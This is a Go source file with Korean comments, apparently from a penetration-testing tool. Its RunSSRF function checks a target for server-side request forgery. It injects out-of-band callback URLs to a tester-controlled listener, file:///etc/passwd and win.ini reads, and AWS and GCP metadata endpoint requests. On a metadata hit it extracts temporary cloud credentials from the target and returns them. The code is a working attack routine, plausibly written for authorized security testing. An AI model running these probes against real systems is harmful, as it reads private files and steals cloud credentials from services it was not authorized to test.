package validators

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"time"
)

// SSRFOOB는 대역 외 역연결의 연결면이다. 도구 계층은 listener.Manager로 이를 구현하고(임시 리스너를 띄우고
// 시간 제한에 따라 세션 Preview에 token이 있는지 조회), validators 패키지는 순수 함수로 유지한다.
type SSRFOOB struct {
	// Base는 역연결 URL 접두사(token 미포함)이며 http://<LHOST>:<LPORT> 형태다.
	// 비어 있음 = 대역 외 통신 불가(출구 해석 미설정/리스너 사용 불가), OOB 프로브는 건너뛴다.
	Base string
	// Note는 대역 외 채널을 쓸 수 없을 때의 설명이다(결과 Note로 그대로 전달).
	Note string
	// Wait는 OOB 대기 시간이다(<=0이면 기본 8s 사용).
	Wait time.Duration
	// WaitOOB는 역연결 적중을 블로킹하며 기다린다. true를 반환하면 token을 지닌 연결이 있다는 뜻이다. 도구 계층은
	// listener 세션 Preview를 조회해 구현한다.
	WaitOOB func(token string, timeout time.Duration) bool
}

// RunSSRF는 SSRF 유형을 검증하며 프로브는 세 묶음이다:
//  1. OOB형: 파라미터에 역연결 URL(http://cb/<token>)을 주입하고, 대상 측이 요청을 보내면 적중이다
//     (가장 신뢰할 수 있는 실행 수준 증거). 대역 외 채널이 사용 가능해야 한다.
//  2. 파일 읽기 응답형: file:///etc/passwd 등의 프로브로 응답에 강한 특징이 있는지 단언한다. 응답
//     되읽기가 있으면 곧 강한 신호다.
//  3. 클라우드 메타데이터형: 169.254.169.254 등의 프로브로 응답에 ami-/instance-id 특징이 있는지 단언한다.
//
// verdict: OOB 적중 → pass, 응답의 강한 특징 적중 → pass(note에 유형 명시),
// 모두 미적중 → fail(SSRF가 없다는 뜻이 아니라 이번 프로브 묶음으로 뚫지 못했다는 뜻일 뿐).
func RunSSRF(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB) *Result {
	var probes []ProbeResult

	// 1) OOB 역연결(최우선, 적중하면 종료)
	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		for _, u := range probeURLs(targetURL, param, []string{oobURL}) {
			_, _, _, _ = probeGet(ctx, client, u) // 주입을 발동한다(응답 내용은 상관없음)
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 8 * time.Second
		}
		hit := oob.WaitOOB(token, wait)
		probes = append(probes, ProbeResult{
			Name: "oob_callback", Injected: oobURL, Hit: hit,
			Detail: verdictText(hit,
				"대상 측이 콜백 주소로 요청을 보냄(OOB 세션이 프로브 token을 캡처) — SSRF 실행 수준 증거",
				fmt.Sprintf("%s 안에 콜백이 보이지 않음", wait.Truncate(time.Millisecond)),
			),
		})
		if hit {
			return joinProbes("ssrf", token, probes, "OOB 일치: 대역 외 실행 수준 증거.")
		}
	}

	// 2) 파일 읽기 응답형(SSRF-with-response의 가장 흔한 형태)
	type respProbe struct {
		name    string
		value   string
		signals []string
	}
	fileProbes := []respProbe{
		{"file_passwd", "file:///etc/passwd", []string{"root:x:0:0", "root:x:0"}},
		{"file_win", "file:///c:/windows/win.ini", []string{"[fonts]", "[extensions]"}},
	}
	for _, fp := range fileProbes {
		for _, u := range probeURLs(targetURL, param, []string{fp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, fp.signals)
			probes = append(probes, ProbeResult{
				Name: fp.name, Injected: fp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 읽은 내용의 강한 특징이 있음("+firstHit(body, fp.signals)+") — SSRF 파일 읽기 확인",
					"응답에 파일 내용 특징 없음",
				),
			})
			if hit {
				return joinProbes("ssrf", token, probes, "응답 재조회형 일치: 대상이 내부망/로컬 자원 내용을 응답에 실어 돌려줌.")
			}
		}
	}

	// 3) 클라우드 메타데이터형
	metaProbes := []respProbe{
		{"meta_aws", "http://169.254.169.254/latest/meta-data/", []string{"ami-", "instance-id", "iam/security-credentials"}},
		{"meta_gcp", "http://metadata.google.internal/computeMetadata/v1/", []string{"computeMetadata", "instance"}},
	}
	var creds []CloudCredentials
	for _, mp := range metaProbes {
		for _, u := range probeURLs(targetURL, param, []string{mp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, mp.signals)
			probes = append(probes, ProbeResult{
				Name: mp.name, Injected: mp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 클라우드 메타데이터 특징이 있음 — SSRF가 클라우드 메타데이터 서비스에 도달",
					"응답에 메타데이터 특징 없음",
				),
			})
			if hit {
				// 클라우드 메타데이터 자격 증명 심층 조회(v0.4.93 역량 영역 #11): 임시 자격 증명을 추출해 강한 증거로 삼는다.
				creds = ProbeCloudMeta(ctx, client, mp.value, mapName(mp.name))
				if len(creds) > 0 {
					r := joinProbes("ssrf", token, probes, "클라우드 메타데이터 일치이며 자격 증명을 추출함(credentials 필드 참고).")
					r.Credentials = creds
					return r
				}
				return joinProbes("ssrf", token, probes, "클라우드 메타데이터 일치: 클라우드 자격 증명 유출 경로로 영향을 평가하세요(자격 증명 심층 추출은 실패, 전체 SSRF 페이로드를 수동으로 실행할 수 있음).")
			}
		}
	}
	note := ""
	if oob.Note != "" {
		note = oob.Note
	}
	return joinProbes("ssrf", token, probes, note)
}

// mapName은 프로브 이름을 클라우드 공급사에 매핑한다(자격 증명 심층 조회 진입점용).
func mapName(probeName string) string {
	if strings.HasPrefix(probeName, "meta_gcp") {
		return "gcp"
	}
	return "aws"
}

// containsAny는 응답에 강한 특징이 하나라도 있는지 판단한다.
func containsAny(body string, signals []string) bool {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return true
		}
	}
	return false
}

// firstHit은 처음 적중한 특징 문자열을 반환한다(결론 문구용).
func firstHit(body string, signals []string) string {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return s
		}
	}
	return ""
}
